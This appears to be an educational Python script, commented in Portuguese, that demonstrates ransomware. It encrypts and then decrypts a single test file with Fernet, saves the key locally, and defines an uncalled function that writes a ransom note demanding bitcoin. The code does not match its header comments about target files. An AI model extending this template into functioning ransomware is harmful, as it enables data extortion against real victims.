# Para esse exemplo de ransoawre foi criado uma pasta nomeada MALWARE, com um arquivo
# dados_confidencias.txt e um subpasta nomeada test_files contendo o arquivo senha.txt
#em seu interior, para executálo é necessario salvar e digitar no terminal ./ransoware.py

from cryptography.fernet import Fernet

# 1. Gerar e salvar uma chave
def gerar_chave():
    chave = Fernet.generate_key()

    with open("chave.key", "wb") as arquivo:
        arquivo.write(chave)

    return chave


# 2. Carregar a chave salva
def carregar_chave():
    with open("chave.key", "rb") as arquivo:
        return arquivo.read()


# 3. Criptografar um único arquivo de teste
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)

    with open(arquivo, "rb") as file:
        dados = file.read()

    dados_criptografados = f.encrypt(dados)

    with open(arquivo + ".enc", "wb") as file:
        file.write(dados_criptografados)


# 4. Descriptografar o arquivo de teste
def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)

    with open(arquivo, "rb") as file:
        dados = file.read()

    dados_originais = f.decrypt(dados)

    with open("arquivo_recuperado.txt", "wb") as file:
        file.write(dados_originais)



#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereco e o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seud dados.\n")


# 6. Execução principal
def main():
    chave = gerar_chave()

    criptografar_arquivo("teste.txt", chave)

    chave_carregada = carregar_chave()

    descriptografar_arquivo("teste.txt.enc", chave_carregada)

    print("criptografia concluído!")
    print("Arquivo original recuperado com sucesso.")


# Iniciar o programa
if __name__ == "__main__":
    main()

       





